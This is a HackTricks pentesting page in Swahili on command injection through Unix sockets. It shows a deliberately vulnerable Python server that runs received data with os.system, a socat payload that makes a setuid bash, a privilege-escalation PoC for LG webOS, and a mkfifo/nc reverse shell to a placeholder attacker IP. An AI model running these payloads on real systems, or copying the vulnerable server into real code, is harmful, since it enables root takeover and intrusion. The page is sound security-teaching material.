# <span class="translation-source-anchor" id="socket-command-injection"></span>Uingizaji wa Amri kupitia Soketi

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Mfano wa kufunga soketi kwa kutumia Python

Katika mfano ufuatao, **soketi ya Unix inaundwa** (`/tmp/socket_test.s`) na kila kitu **kinachopokelewa** **kitatekelezwa** na `os.system`.Najua kwamba hutakutana na hali hii katika mazingira halisi, lakini lengo la mfano huu ni kuona jinsi msimbo unaotumia soketi za Unix unavyoonekana, na jinsi ya kushughulikia ingizo katika hali mbaya zaidi inayowezekana.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

**Tekeleza** msimbo kwa kutumia Python: `python s.py` na **angalia jinsi soketi inavyosikiliza**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**Itumie vibaya**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>Uchunguzi kifani: Kuongezeka kwa mamlaka kunakoanzishwa na ishara kupitia soketi ya UNIX inayomilikiwa na root (LG webOS)

Baadhi ya daemoni zenye mamlaka huweka wazi soketi ya UNIX inayomilikiwa na root, inayokubali ingizo lisiloaminika na kuhusisha vitendo vya mamlaka ya juu na vitambulisho vya nyuzi na ishara. Ikiwa itifaki inamruhusu mteja asiye na mamlaka kuathiri ni nyuzi gani asilia inayolengwa, unaweza kuchochea njia ya msimbo yenye mamlaka na kuongeza mamlaka.<sup>[[1]](#references)[[2]](#references)</sup>

Makala kuu ya uchunguzi na ufichuzi inaeleza mfuatano ufuatao.<sup>[[1]](#references)[[2]](#references)</sup>

Muundo ulioonekana:
- Unganisha kwenye soketi inayomilikiwa na root (kwa mfano, /tmp/remotelogger).
- Unda nyuzi na upate kitambulisho chake cha nyuzi asilia (TID).
- Tuma TID (ikiwa imepakiwa) pamoja na data ya kujaza kama ombi; pokea uthibitisho wa kupokelewa.
- Tuma ishara mahususi kwa TID hiyo ili kuchochea tabia yenye mamlaka ya juu.

PoC iliyofupishwa hapa chini inafuata mfuatano huo.<sup>[[1]](#references)[[2]](#references)</sup>
Muhtasari wa chini kabisa wa PoC:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

Ili kubadilisha hili kuwa ganda la root, unaweza kutumia mbinu rahisi ya bomba lenye jina + nc.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- Aina hii ya hitilafu hutokana na kuamini thamani zinazotokana na hali ya mteja asiye na mamlaka (TID) na kuzifungamanisha na vidhibiti vya ishara au mantiki yenye mamlaka.<sup>[[1]](#references)</sup>
- Imarisha usalama kwa kutekeleza ukaguzi wa taarifa za utambulisho kwenye soketi, kuthibitisha miundo ya ujumbe, na kutenganisha shughuli zenye mamlaka na vitambulisho vya nyuzi vinavyotolewa kutoka nje.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Jailbreak ya webOS kwa kujifurahisha tu](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [LG WebOS TV: Kuvuka Njia, Kukwepa Uthibitishaji na Kudhibiti Kifaa Chote (Ufichuzi wa SSD)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
